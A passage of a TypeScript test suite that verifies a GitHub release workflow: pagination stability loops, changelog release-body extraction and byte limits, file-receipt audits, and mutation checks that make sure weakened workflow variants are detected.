  INVENTORY=$(project "$RELEASES")
done`;
    const ambiguityPrematureClose = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  COUNT=$(count_exact_tag)
  if [ "$COUNT" -gt 1 ]; then
  fi
  echo "duplicate releases for tag"
  exit 1
  fi
  INVENTORY=$(project "$RELEASES")
done`;
    const ambiguityPostGuardContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  COUNT=$(count_exact_tag)
  if [ "$COUNT" -gt 1 ]; then
    echo "duplicate releases for tag"
    exit 1
  fi
  continue
  INVENTORY=$(project "$RELEASES")
done`;
    expect(releaseTagAmbiguityProblems(ambiguityPositive, ambiguitySpec)).toEqual([]);
    for (const invalidAmbiguity of [ambiguityFailOpen, ambiguityPrematureClose, ambiguityPostGuardContinue]) {
      expect(releaseTagAmbiguityProblems(invalidAmbiguity, ambiguitySpec)).toContain(WRITE_AWARE_PAGINATION_PROBLEM);
    }

    const fixedPointSpec: PaginationFixedPointSpec = {
      init: 'PREVIOUS_INVENTORY=""',
      loop: "for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do",
      observation: "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length')",
      projection: "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]')",
      compare: 'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then',
      assignment: 'PREVIOUS_INVENTORY="$INVENTORY"',
      terminal: 'if [ "$page_attempt" -eq 2 ]; then',
      failure: "inventory did not stabilize",
      wait: "sleep 1",
      consume: 'if [ "$COUNT" -eq 1 ]; then break; fi',
      reset: 'PREVIOUS_INVENTORY=""',
      exactLoopResets: 3
    };
    const fixedPointPositive = `PREVIOUS_INVENTORY=""
for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    PREVIOUS_INVENTORY=""
    continue
  fi
  if ! ITEMS=$(strict_decode "$PAGES"); then
    PREVIOUS_INVENTORY=""
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
  if [ "$COUNT" -eq 1 ]; then
    INVENTORY=$(printf '%s' "$ITEMS" | jq -c '[.[] | [.id]]')
    if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then
      PREVIOUS_INVENTORY="$INVENTORY"
      if [ "$page_attempt" -eq 2 ]; then
        echo "inventory did not stabilize"
        exit 1
      fi
      sleep 1
      continue
    fi
  else
    PREVIOUS_INVENTORY=""
  fi
  if [ "$COUNT" -eq 1 ]; then break; fi
done`;
    const fixedPointSingleObservation = `PREVIOUS_INVENTORY=""
for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  PREVIOUS_INVENTORY=""
  PREVIOUS_INVENTORY=""
  PREVIOUS_INVENTORY=""
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
  INVENTORY=$(printf '%s' "$ITEMS" | jq -c '[.[] | [.id]]')
  if [ "$COUNT" -eq 1 ]; then break; fi
done`;
    const fixedPointPrematureBreak = `PREVIOUS_INVENTORY=""
for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  PREVIOUS_INVENTORY=""
  PREVIOUS_INVENTORY=""
  PREVIOUS_INVENTORY=""
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
  INVENTORY=$(printf '%s' "$ITEMS" | jq -c '[.[] | [.id]]')
  if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then
    PREVIOUS_INVENTORY="$INVENTORY"
    if [ "$page_attempt" -eq 2 ]; then
      echo "inventory did not stabilize"
      exit 1
    fi
    sleep 1
    continue
    break
  fi
  if [ "$COUNT" -eq 1 ]; then break; fi
done`;
    const fixedPointWriteReplay =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue fi release create "$TAG" if [ "$COUNT" -eq 1 ]; then break; fi done';
    const fixedPointSemicolonBreak =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue; break; fi if [ "$COUNT" -eq 1 ]; then break; fi done';
    const fixedPointEarlyConsume =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$COUNT" -eq 1 ]; then break; fi ' +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue fi if [ "$COUNT" -eq 1 ]; then break; fi done';
    const fixedPointExitSuccess =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" exit 0; ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue fi if [ "$COUNT" -eq 1 ]; then break; fi done';
    const fixedPointObservationContinue =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') continue " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue fi if [ "$COUNT" -eq 1 ]; then break; fi done';
    const fixedPointPostCompareContinue =
      'PREVIOUS_INVENTORY="" for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do ' +
      'PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" PREVIOUS_INVENTORY="" ' +
      "COUNT=$(printf '%s' \"$ITEMS\" | jq 'length') " +
      "INVENTORY=$(printf '%s' \"$ITEMS\" | jq -c '[.[] | [.id]]') " +
      'if [ "$INVENTORY" != "$PREVIOUS_INVENTORY" ]; then PREVIOUS_INVENTORY="$INVENTORY" ' +
      'if [ "$page_attempt" -eq 2 ]; then echo "inventory did not stabilize" exit 1 fi ' +
      'sleep 1 continue fi continue if [ "$COUNT" -eq 1 ]; then break; fi done';
    expect(paginationFixedPointProblems(fixedPointPositive, fixedPointSpec)).toEqual([]);
    for (const invalidFixedPoint of [
      fixedPointSingleObservation,
      fixedPointPrematureBreak,
      fixedPointWriteReplay,
      fixedPointSemicolonBreak,
      fixedPointEarlyConsume,
      fixedPointExitSuccess,
      fixedPointObservationContinue,
      fixedPointPostCompareContinue
    ]) {
      expect(paginationFixedPointProblems(invalidFixedPoint, fixedPointSpec)).toContain(WRITE_AWARE_PAGINATION_PROBLEM);
    }

    const oldRelease = { id: 3, tag_name: "old", draft: false, prerelease: false };
    const candidateRelease = { id: 4, tag_name: "v4.0.0-rc.3", draft: true, prerelease: true };
    const stableReleasePages = [[candidateRelease], [oldRelease]];
    const shiftedThenStableReleasePages = [
      stableReleasePages,
      [[oldRelease], [{ ...oldRelease }]],
      stableReleasePages,
      stableReleasePages
    ];
    let acceptedReleaseInventory: Record<string, unknown>[] | null = null;
    let previousReleaseProjection: string | undefined;
    let paginationObservationAttempts = 0;
    for (const observation of shiftedThenStableReleasePages) {
      paginationObservationAttempts += 1;
      try {
        const inventory = flattenPaginatedArrays(observation, "release");
        const projection = JSON.stringify(
          inventory.map((item) => [item.id, item.tag_name, item.draft, item.prerelease])
        );
        if (projection !== previousReleaseProjection) {
          previousReleaseProjection = projection;
          continue;
        }
        acceptedReleaseInventory = inventory;
        break;
      } catch {
        previousReleaseProjection = undefined;
      }
    }
    expect(paginationObservationAttempts).toBe(4);
    expect(acceptedReleaseInventory).toEqual([candidateRelease, oldRelease]);
    expect(() => flattenPaginatedArrays(shiftedThenStableReleasePages[1], "release")).toThrow(/duplicate id/);

    const conflictingRelease = { ...candidateRelease, id: candidateRelease.id + 1 };
    const conflictingInventory = flattenPaginatedArrays([[candidateRelease, conflictingRelease]], "release");
    const conflictingTagMatches = conflictingInventory.filter((item) => item.tag_name === candidateRelease.tag_name);
    let stableTagAmbiguityFailure: string | null = null;
    if (conflictingTagMatches.length > 1) stableTagAmbiguityFailure = "duplicate releases for exact tag";
    expect(stableTagAmbiguityFailure).toMatch(/duplicate releases/);

    let persistentAttempts = 0;
    let repeatedCreateCalls = 0;
    let terminalPaginationFailure: string | null = null;
    for (const observation of Array.from({ length: 12 }, () => shiftedThenStableReleasePages[1])) {
      persistentAttempts += 1;
      try {
        flattenPaginatedArrays(observation, "release");
      } catch {
        if (persistentAttempts === 12) {
          terminalPaginationFailure = "paginated release inventory remained unstable after 12 attempts";
        }
        continue;
      }
      repeatedCreateCalls += 1;
    }
    expect(persistentAttempts).toBe(12);
    expect(terminalPaginationFailure).toMatch(/remained unstable after 12 attempts/);
    expect(repeatedCreateCalls).toBe(0);

    const zeroReleasePages: unknown[][] = [[]];
    let successfulZeroObservations = 0;
    for (const observation of [
      zeroReleasePages,
      shiftedThenStableReleasePages[1],
      zeroReleasePages,
      zeroReleasePages,
      zeroReleasePages,
      zeroReleasePages,
      zeroReleasePages
    ]) {
      try {
        if (flattenPaginatedArrays(observation, "release").length === 0) successfulZeroObservations += 1;
      } catch {
        // A failed epoch consumes budget but cannot count as authoritative absence.
      }
    }
    expect(successfulZeroObservations).toBe(6);
  });

  // This mutation oracle intentionally exercises thousands of structural checks.
  // PR #443's first full coverage run completed the expanded 560-case oracle in
  // 217.8s, leaving too little headroom under the former 240s bound. Keep scoped
  // 330s hang detection below the 20-minute full-suite job circuit breaker.
  it("keeps release.yml wired to the shared evaluator and an exact mirrored inventory", () => {
    let replacementCallbackCalls = 0;
    const countingReplacement: MutationReplacer = () => {
      replacementCallbackCalls++;
      return "omega";
    };

    expect(() => replaceExactly("alpha", "missing", countingReplacement)).toThrow(
      /expected 1 occurrence\(s\), found 0/
    );
    expect(() => replaceExactly("current-shape", "stale-shape", "omega")).toThrow(
      /expected 1 occurrence\(s\), found 0/
    );
    expect(() => replaceExactly("alpha alpha", "alpha", countingReplacement)).toThrow(
      /expected 1 occurrence\(s\), found 2/
    );
    expect(() => replaceAllExactly("alpha", "missing", countingReplacement)).toThrow(
      /expected 1 occurrence\(s\), found 0/
    );
    expect(() => replaceAllExactly("alpha alpha", "alpha", countingReplacement)).toThrow(
      /expected 1 occurrence\(s\), found 2/
    );
    expect(replacementCallbackCalls).toBe(0);
    expect(() => replaceExactly("alpha", "", "omega")).toThrow(/must not be empty/);
    expect(() => replaceExactly("alpha", "alpha", "omega", 0)).toThrow(/positive safe integer/);
    expect(() => replaceExactly("alpha", "alpha", "omega", 1.5)).toThrow(/positive safe integer/);
    expect(() => replaceExactly("alpha", "alpha", "omega", Number.MAX_SAFE_INTEGER + 1)).toThrow(
      /positive safe integer/
    );
    expect(() => replaceExactly("alpha", "alpha", "alpha")).toThrow(/did not change its source/);
    expect(() => replaceAllExactly("alpha", "alpha", "alpha")).toThrow(/did not change its source/);
    expect(replaceExactly("alpha alpha", "alpha", "omega", 2)).toBe("omega alpha");
    expect(replaceAllExactly("alpha alpha", "alpha", "omega", 2)).toBe("omega omega");
    expect(replaceExactly("left alpha right", "alpha", "$`|$&|$'|$$")).toBe("left left |alpha| right|$ right");
    expect(replaceExactly("alpha", "alpha", "$1|$01|$<name>|$0")).toBe("$1|$01|$<name>|$0");
    expect(replaceExactly("alpha", "alpha", () => "$&")).toBe("$&");
    expect(() => replaceExactly("alpha", "alpha", "$&")).toThrow(/did not change its source/);
    expect(
      replaceExactly("alpha", "ph", (_match: string, offset: number, whole: string) => `PH@${offset}/${whole.length}`)
    ).toBe("alPH@2/5a");
    const literalReplacementOffsets: number[] = [];
    expect(
      replaceAllExactly(
        "a-a",
        "a",
        (_match: string, offset: number) => {
          literalReplacementOffsets.push(offset);
          return "b";
        },
        2
      )
    ).toBe("b-b");
    expect(literalReplacementOffsets).toEqual([0, 2]);
    expect(replaceAllExactly("a-a", "a", "$`|$&|$'", 2)).toBe("|a|-a-a-|a|");

    const releaseBodyVersion = "4.0.0-rc.3";
    const releaseBodyHeading = `## [${releaseBodyVersion}] — 2026-08-11`;
    const exactReleaseBody = "\n> Exact release body\n\n- first\n- second";
    expect(
      extractReleaseBody(
        `${releaseBodyHeading}\n${exactReleaseBody}\n\n## [4.0.0-rc.2] — 2026-08-10\n\nOlder body`,
        releaseBodyVersion
      )
    ).toBe(exactReleaseBody);
    expect(extractReleaseBody(`${releaseBodyHeading}\n${exactReleaseBody}`, releaseBodyVersion)).toBe(exactReleaseBody);
    for (const terminalLf of ["", "\n", "\n\n\n"]) {
      expect(extractReleaseBody(`${releaseBodyHeading}\nBody${terminalLf}`, releaseBodyVersion)).toBe("Body");
    }

    const asciiLimitBody = "a".repeat(125_000);
    expect(extractReleaseBody(`${releaseBodyHeading}\n${asciiLimitBody}`, releaseBodyVersion)).toBe(asciiLimitBody);
    const multibyteBody = "Русский язык";
    const extractedMultibyteBody = extractReleaseBody(`${releaseBodyHeading}\n${multibyteBody}`, releaseBodyVersion);
    expect(Array.from(extractedMultibyteBody)).toHaveLength(12);
    expect(Buffer.byteLength(extractedMultibyteBody, "utf8")).toBe(23);
    const multibyteLimitBody = "é".repeat(62_500);
    expect(extractReleaseBody(`${releaseBodyHeading}\n${multibyteLimitBody}`, releaseBodyVersion)).toBe(
      multibyteLimitBody
    );
    expect(Array.from(multibyteLimitBody)).toHaveLength(62_500);
    expect(Buffer.byteLength(multibyteLimitBody, "utf8")).toBe(125_000);

    expect(() => extractReleaseBody("## [4.0.0-rc.2] — 2026-08-10\nBody", releaseBodyVersion)).toThrow(
      /missing.*heading|heading.*missing/iu
    );
    expect(() =>
      extractReleaseBody(`${releaseBodyHeading}\nFirst\n${releaseBodyHeading}\nSecond`, releaseBodyVersion)
    ).toThrow(/duplicat.*heading|heading.*duplicat/iu);
    for (const malformedHeading of [
      `## [${releaseBodyVersion}] - 2026-08-11\nBody`,
      `## [${releaseBodyVersion}] — 2026-8-11\nBody`,
      `## [${releaseBodyVersion}] — 2026-08-11 trailing\nBody`
    ]) {
      expect(() => extractReleaseBody(malformedHeading, releaseBodyVersion)).toThrow(/exact.*heading|heading.*exact/iu);
    }
    for (const emptyBody of [`${releaseBodyHeading}`, `${releaseBodyHeading}\n\n \t\n`]) {
      expect(() => extractReleaseBody(emptyBody, releaseBodyVersion)).toThrow(/empty|whitespace/iu);
    }
    expect(() => extractReleaseBody(`${releaseBodyHeading}\n${"a".repeat(125_001)}`, releaseBodyVersion)).toThrow(
      /125000|limit/iu
    );
    expect(() => extractReleaseBody(`${releaseBodyHeading}\n${"é".repeat(62_500)}a`, releaseBodyVersion)).toThrow(
      /125000|byte.*limit|limit.*byte/iu
    );
    expect(() => extractReleaseBody(`${releaseBodyHeading}\nBody\u0000tail`, releaseBodyVersion)).toThrow(
      /U\+0000|NUL/iu
    );
    expect(() => extractReleaseBody(`${releaseBodyHeading}\r\nBody`, releaseBodyVersion)).toThrow(/canonical LF/iu);

    const releaseBodyScratch = createOwnedScratch();
    try {
      const releaseBodyScratchRoot = realpathSync(releaseBodyScratch.path);
      const releaseBodyPath = join(releaseBodyScratchRoot, "release-notes.md");
      const releaseBodyChangelog = `${releaseBodyHeading}\n${exactReleaseBody}\n\n`;
      const releaseBodyReceipt = createReleaseBodyFile(releaseBodyChangelog, releaseBodyVersion, releaseBodyPath);
      expect(releaseBodyReceipt).toEqual({
        path: releaseBodyPath,
        sha256: createHash("sha256").update(exactReleaseBody, "utf8").digest("hex"),
        bytes: Buffer.byteLength(exactReleaseBody, "utf8"),
        chars: Array.from(exactReleaseBody).length
      });
      const releaseBodyStat = lstatSync(releaseBodyPath);
      expect(releaseBodyStat.isFile()).toBe(true);
      expect(releaseBodyStat.isSymbolicLink()).toBe(false);
      expect(releaseBodyStat.mode & 0o777).toBe(0o600);
      expect(readFileSync(releaseBodyPath, "utf8")).toBe(exactReleaseBody);
      expect(() => createReleaseBodyFile(releaseBodyChangelog, releaseBodyVersion, releaseBodyPath)).toThrow(
        /already exists|exclusive|refus|EEXIST/iu
      );
      expect(
        auditReleaseBodyFile(
          releaseBodyReceipt.path,
          releaseBodyReceipt.sha256,
          String(releaseBodyReceipt.bytes),
          String(releaseBodyReceipt.chars)
        )
      ).toEqual(releaseBodyReceipt);

      const releaseBodyCliPath = join(releaseBodyScratchRoot, "release-notes-cli.md");
      const releaseBodyCreateCli = runReleaseIntegrityCli(
        ["release-body-create", releaseBodyVersion, releaseBodyCliPath],
        releaseBodyChangelog
      );
      expect(releaseBodyCreateCli.status).toBe(0);
      const releaseBodyCliReceipt = JSON.parse(releaseBodyCreateCli.stdout) as typeof releaseBodyReceipt;
      expect(releaseBodyCliReceipt).toEqual({ ...releaseBodyReceipt, path: releaseBodyCliPath });
      expect(releaseBodyCreateCli.stdout).not.toContain(exactReleaseBody);
      const releaseBodyAuditCli = runReleaseIntegrityCli([
        "release-body-audit",
        releaseBodyCliReceipt.path,
        releaseBodyCliReceipt.sha256,
        String(releaseBodyCliReceipt.bytes),
        String(releaseBodyCliReceipt.chars)
      ]);
      expect(releaseBodyAuditCli.status).toBe(0);
      expect(JSON.parse(releaseBodyAuditCli.stdout)).toEqual(releaseBodyCliReceipt);
      expect(releaseBodyAuditCli.stdout).not.toContain(exactReleaseBody);
      expect(runReleaseIntegrityCli(["release-body-create", releaseBodyVersion]).status).not.toBe(0);
      expect(
        runReleaseIntegrityCli([
          "release-body-create",
          releaseBodyVersion,
          join(releaseBodyScratchRoot, "must-not-exist.md"),
          "extra"
        ]).status
      ).not.toBe(0);
      expect(
        runReleaseIntegrityCli([
          "release-body-audit",
          releaseBodyCliReceipt.path,
          releaseBodyCliReceipt.sha256,
          String(releaseBodyCliReceipt.bytes)
        ]).status
      ).not.toBe(0);
      expect(
        runReleaseIntegrityCli([
          "release-body-audit",
          releaseBodyCliReceipt.path,
          releaseBodyCliReceipt.sha256,
          String(releaseBodyCliReceipt.bytes),
          String(releaseBodyCliReceipt.chars),
          "extra"
        ]).status
      ).not.toBe(0);

      expect(() =>
        auditReleaseBodyFile(
          releaseBodyReceipt.path,
          "0".repeat(64),
          releaseBodyReceipt.bytes,
          releaseBodyReceipt.chars
        )
      ).toThrow(/digest|SHA-256|receipt/iu);
      expect(() =>
        auditReleaseBodyFile(
          releaseBodyReceipt.path,
          releaseBodyReceipt.sha256,
          releaseBodyReceipt.bytes + 1,
          releaseBodyReceipt.chars
        )
      ).toThrow(/byte|receipt/iu);
      expect(() =>
        auditReleaseBodyFile(
          releaseBodyReceipt.path,
          releaseBodyReceipt.sha256,
          releaseBodyReceipt.bytes,
          releaseBodyReceipt.chars + 1
        )
      ).toThrow(/character|receipt/iu);
      expect(() =>
        auditReleaseBodyFile(
          "release-notes.md",
          releaseBodyReceipt.sha256,
          releaseBodyReceipt.bytes,
          releaseBodyReceipt.chars
        )
      ).toThrow(/absolute path|canonical.*path/iu);
      expect(() =>
        auditReleaseBodyFile(
          join(releaseBodyScratchRoot, "missing.md"),
          releaseBodyReceipt.sha256,
          releaseBodyReceipt.bytes,
          releaseBodyReceipt.chars
        )
      ).toThrow(/missing|open|regular|ENOENT|no such file/iu);

      const symlinkPath = join(releaseBodyScratchRoot, "release-notes-link.md");
      symlinkSync(releaseBodyPath, symlinkPath, "file");
      expect(() =>
        auditReleaseBodyFile(symlinkPath, releaseBodyReceipt.sha256, releaseBodyReceipt.bytes, releaseBodyReceipt.chars)
      ).toThrow(/symlink|symbolic|NOFOLLOW/iu);

      const tamperedPath = join(releaseBodyScratchRoot, "release-notes-tampered.md");
      const tamperedReceipt = createReleaseBodyFile(releaseBodyChangelog, releaseBodyVersion, tamperedPath);
      writeFileSync(tamperedPath, `${exactReleaseBody}!`, { encoding: "utf8", mode: 0o600 });
      expect(() =>
        auditReleaseBodyFile(tamperedReceipt.path, tamperedReceipt.sha256, tamperedReceipt.bytes, tamperedReceipt.chars)
      ).toThrow(/digest|byte|character|receipt/iu);

      const hardlinkPath = join(releaseBodyScratchRoot, "release-notes-hardlink.md");
      linkSync(releaseBodyPath, hardlinkPath);
      expect(() =>
        auditReleaseBodyFile(
          hardlinkPath,
          releaseBodyReceipt.sha256,
          releaseBodyReceipt.bytes,
          releaseBodyReceipt.chars
        )
      ).toThrow(/link|regular|owned/iu);

      const wrongModePath = join(releaseBodyScratchRoot, "release-notes-mode.md");
      const wrongModeReceipt = createReleaseBodyFile(releaseBodyChangelog, releaseBodyVersion, wrongModePath);
      chmodSync(wrongModePath, 0o644);
      expect(() =>
        auditReleaseBodyFile(
          wrongModeReceipt.path,
          wrongModeReceipt.sha256,
          wrongModeReceipt.bytes,
          wrongModeReceipt.chars
        )
      ).toThrow(/0600|mode/iu);
    } finally {
      removeOwnedScratch(releaseBodyScratch);
    }

    const releaseBodyWorkflow = releaseWorkflowFixture(
      readFileSync(new URL("../.github/workflows/release.yml", import.meta.url), "utf8"),
      readFileSync(new URL("../.github/scripts/release-mcpb-github-transaction.sh", import.meta.url), "utf8")
    );
    const canonicalReleaseBodyProblem = "every release snapshot must bind the exact canonical title and CHANGELOG body";
    const spliceFirstReleaseBodyLiteral = (source: string, needle: string, replacement: string) => {
      const start = source.indexOf(needle);
      expect(start, `release-body control anchor must exist: ${needle}`).toBeGreaterThanOrEqual(0);
      return source.slice(0, start) + replacement + source.slice(start + needle.length);
    };
    const spliceLastReleaseBodyLiteral = (source: string, needle: string, replacement: string) => {
      const start = source.lastIndexOf(needle);
      expect(start, `release-body control anchor must exist: ${needle}`).toBeGreaterThanOrEqual(0);
      return source.slice(0, start) + replacement + source.slice(start + needle.length);
    };
    expect(githubReleaseTransactionProblems(releaseBodyWorkflow)).toEqual([]);
    const releaseBodyProducerStart = releaseBodyWorkflow.indexOf(
      "      - name: Materialize bounded GitHub Release body"
    );
    const releaseBodyPreflightStart = releaseBodyWorkflow.indexOf(
      "      - name: Preflight existing GitHub release and every release asset",
      releaseBodyProducerStart
    );
    expect(releaseBodyProducerStart).toBeGreaterThanOrEqual(0);
    expect(releaseBodyPreflightStart).toBeGreaterThan(releaseBodyProducerStart);
    const releaseBodyProducerBlock = releaseBodyWorkflow.slice(releaseBodyProducerStart, releaseBodyPreflightStart);
    const duplicatedReleaseBodyProducer =
      releaseBodyWorkflow.slice(0, releaseBodyPreflightStart) +
      releaseBodyProducerBlock +
      releaseBodyWorkflow.slice(releaseBodyPreflightStart);
    const releaseBodyWorkflowWithoutProducer =
      releaseBodyWorkflow.slice(0, releaseBodyProducerStart) + releaseBodyWorkflow.slice(releaseBodyPreflightStart);
    const preflightStartWithoutProducer = releaseBodyWorkflowWithoutProducer.indexOf(
      "      - name: Preflight existing GitHub release and every release asset"
    );
    const lateReleaseBodyProducerStart = releaseBodyWorkflowWithoutProducer.indexOf(
      "      - name: Prepare draft GitHub Release"
    );
    expect(preflightStartWithoutProducer).toBeGreaterThanOrEqual(0);
    expect(lateReleaseBodyProducerStart).toBeGreaterThan(preflightStartWithoutProducer);
    const lateReleaseBodyProducer =
      releaseBodyWorkflowWithoutProducer.slice(0, lateReleaseBodyProducerStart) +
      releaseBodyProducerBlock +
      releaseBodyWorkflowWithoutProducer.slice(lateReleaseBodyProducerStart);
    const releaseBodyWorkflowMutants = [
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        "- name: Materialize bounded GitHub Release body",
        "- name: Materialize unverified GitHub Release body"
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        '(keys | sort) == ["bytes", "chars", "path", "sha256"]',
        '(keys | sort) == ["bytes", "path", "sha256"]'
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        '(.bytes | type == "number" and floor == . and . > 0 and . <= 125000)',
        '(.bytes | type == "number" and floor == . and . > 0 and . <= 125001)'
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        `MCPB_RELEASE_BODY_SHA256: \${{ steps.release_body.outputs.sha256 }}`,
        `MCPB_RELEASE_BODY_SHA25X: \${{ steps.release_body.outputs.sha256 }}`
      ),
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, 'release-body-audit "$NOTES"', 'release-body-check "$NOTES"'),
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, '--notes-file "$NOTES"', '--notes "$NOTES"'),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        '# Frozen release.m389 identity anchor only: awk -v heading="## [$VERSION] — "',
        "# stale release.m389 identity anchor removed"
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        'NOTES="$MCPB_RELEASE_BODY_PATH"',
        'NOTES=$(awk -v heading="## [$VERSION] — " "$CHANGELOG")'
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        'NOTES="$MCPB_RELEASE_BODY_PATH"',
        `NOTES="\${MCPB_RELEASE_BODY_PATH:-See [CHANGELOG.md]}"`
      ),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        '          } >> "$GITHUB_OUTPUT"\n      - name: Preflight existing GitHub release',
        '          } >> "$GITHUB_OUTPUT"\n' +
          '          printf \'body=%s\\n\' "$RELEASE_BODY_RESULT" >> "$GITHUB_ENV"\n' +
          "      - name: Preflight existing GitHub release"
      ),
      duplicatedReleaseBodyProducer,
      lateReleaseBodyProducer
    ];
    for (const releaseBodyWorkflowMutant of releaseBodyWorkflowMutants) {
      expect(githubReleaseTransactionProblems(releaseBodyWorkflowMutant)).toContain(canonicalReleaseBodyProblem);
    }

    // The release snapshot must never travel through an exec'd jq argv: a payload that returns to
    // argv, a missing shim, and an argv fallback must all be reported.
    const releaseStateArgvProblem = "release-state payloads must reach jq through pipes, never an exec'd argv";
    const releaseStateArgvMutants = [
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        "--rawfile enquire_release <(printf '%s' \"$4\")",
        '--argjson release "$4"'
      ),
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, "jq() {", "jq_payload_shim() {"),
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, 'command jq "$@"', 'command jq -n --argjson release "$4"')
    ];
    for (const releaseStateArgvMutant of releaseStateArgvMutants) {
      expect(githubReleaseTransactionProblems(releaseStateArgvMutant)).toContain(releaseStateArgvProblem);
    }

    // A required-job re-run after the gate must never reach the publication PATCH: both readiness
    // re-evaluations are mandatory, must call the reviewed evaluator, and must read the same
    // all-execution job view the gate read.
    const freshChecksProblem =
      "publication must re-evaluate the exact required CI checks immediately before the single PATCH";
    const freshChecksMutants = [
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, "    require_fresh_required_checks\n", ""),
      spliceLastReleaseBodyLiteral(releaseBodyWorkflow, "    require_fresh_required_checks\n", ""),
      spliceFirstReleaseBodyLiteral(releaseBodyWorkflow, '"$RELEASE_EVALUATOR" checks "$SOURCE_SHA"', "true"),
      spliceFirstReleaseBodyLiteral(
        releaseBodyWorkflow,
        "actions/runs/$FRESH_WORKFLOW_RUN_ID/jobs?filter=all&per_page=100",
        "actions/runs/$FRESH_WORKFLOW_RUN_ID/jobs?filter=latest&per_page=100"
      )
    ];
    for (const freshChecksMutant of freshChecksMutants) {
      expect(githubReleaseTransactionProblems(freshChecksMutant)).toContain(freshChecksProblem);
    }

    const oracleSource = readFileSync(new URL("./release-integrity.test.ts", import.meta.url), "utf8");
    expect(releaseMutationInventoryProblems(oracleSource)).toEqual([]);
    const matrixStartOffset = oracleSource.indexOf(RELEASE_MUTATION_MATRIX_START);
    expect(matrixStartOffset).toBeGreaterThan(0);
    const matrixBodyOffset = matrixStartOffset + RELEASE_MUTATION_MATRIX_START.length;
    expect(releaseTransactionExpectationIdentityProblems(oracleSource)).toEqual([]);
    const shadowedDetectorMutation = [
      oracleSource.slice(0, matrixStartOffset),
      "    const githubReleaseTransactionProblems = (_workflow: string): string[] => [];\n",
      oracleSource.slice(matrixStartOffset)
